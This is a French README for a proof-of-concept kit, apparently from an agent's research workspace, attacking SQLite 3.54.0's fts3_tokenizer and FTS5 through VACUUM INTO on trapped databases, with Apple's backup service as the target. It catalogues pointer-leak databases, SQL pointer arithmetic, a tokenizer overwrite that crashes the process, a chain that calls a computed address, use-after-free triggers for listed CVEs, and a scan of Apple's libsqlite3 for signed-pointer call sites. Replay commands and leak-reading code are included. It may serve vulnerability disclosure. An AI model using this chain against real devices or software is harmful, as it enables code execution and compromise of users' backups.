# PoC — fuites d'adresses et appels via fts3_tokenizer / FTS5 (SQLite 3.54.0, VACUUM)

Tout est décrit dans [`../RAPPORT.md`](../RAPPORT.md). Prérequis : CLI `sqlite3_354` et
harnais `sim` / `sim_asan` (mêmes options Apple-like, voir `../RAPPORT.md` §1), construits
dans `/tmp/sqlite-leak`.

## Rejeu automatique

```sh
cd Nobreak/agents/sqlite-leak/pocs
SQLITE354=/tmp/sqlite-leak/sqlite3_354 \
SIM=/tmp/sqlite-leak/sim \
SIM_ASAN=/tmp/sqlite-leak/sim_asan \
sh run_local.sh
```

Le script reconstruit chaque base dans `${TMPDIR:-/tmp}/sqlite-leak-pocs`, lance
`sim run` (ouvre en READONLY puis `VACUUM main INTO`, comme backupd) et affiche les
valeurs de `pwn`. Transcript d'une exécution : `../logs/run_local.txt`.

## Fichiers

| Fichier | Rôle |
| --- | --- |
| `leak_tokenizer_build.sql` | Base piégée bénigne : `pwn` = `hex(fts3_tokenizer('simple'))` (fuite du pointeur de module) |
| `leak_tokenizer_trap.db` | Base déjà construite (8 192 o) pour un test sur appareil (même principe que Test B) |
| `leak_tokenizer_trap_output.db` | Exemple de base de sortie après VACUUM (contient `pwn` avec `60F24A23AE5C0000` + vue `pwn=1`) |
| `leak2_two_rows_build.sql` | Deux lignes `sqlite_schema` : enregistre `x` depuis la fuite puis relit `x` (état conservé) |
| `ptr_arith_plus_64.sql` | Calcule `pointeur + 0x40` en SQL (CTE récursif), `unhex`, enregistre `z` et relit |
| `leak4_overwrite_simple_crash_build.sql` | Remplace `simple` par `0x4141414141414141` puis interroge une table FTS4 → SIGSEGV (x86_64) |
| `leak5_overwrite_simple_control_build.sql` | Contrôle : `copy` = pointeur valide de `simple`, FTS4 → rc=0 |
| `leak6_computed_ptr_build.sql` | Chaîne complète : fuite → `+0x40` en SQL → enregistre `simple` → interroge FTS4 (appel avec l'adresse calculée) |
| `cve_2026_154741_build.sql` | UAF `highlight()` external-content via VACUUM (ASan : READ 4101 dans `strlen`) |
| `cve_2026_152923_vacuum_build.sql` | CVE-2026-152923 adapté en une seule requête smuggled (p=1) : `highlight()` sur curseur rank épuisé |
| `p923_loop.py` | Balayage p=0..5 des sous-requêtes `count(*)` qui alignent `nRead` sur l'ID de curseur |
| `apple_auth_scan.py` | Analyse statique de `libsqlite3.dylib` 27.3 (chemin en argument) : modules tokenizer, `blraaz` du call site, comptage des 881 pointeurs signés candidats `[R+8]` |

## Lecture de la base de sortie

La sortie contient à la fois la table `pwn` créée par VACUUM et la vue `pwn` d'origine :
ouvrir avec `PRAGMA writable_schema=ON` (comme `inspect_backup.py`) :

```python
import sqlite3
con = sqlite3.connect("leak_tokenizer_trap_output.db")
con.execute("PRAGMA writable_schema=ON")
print(con.execute("SELECT v FROM pwn").fetchall())
# [('60F24A23AE5C0000',), (1,)]  -> 1re ligne = pointeur hex (little-endian), 2e = vue
```

Sur un vrai Test B, la base de sortie est le fichier déchiffré de la sauvegarde
(`Manifest.db` → `row-0.db` via `inspect_backup.py`/`iphone-backup-decrypt`), ou la
copie compactée dans la sauvegarde locale.
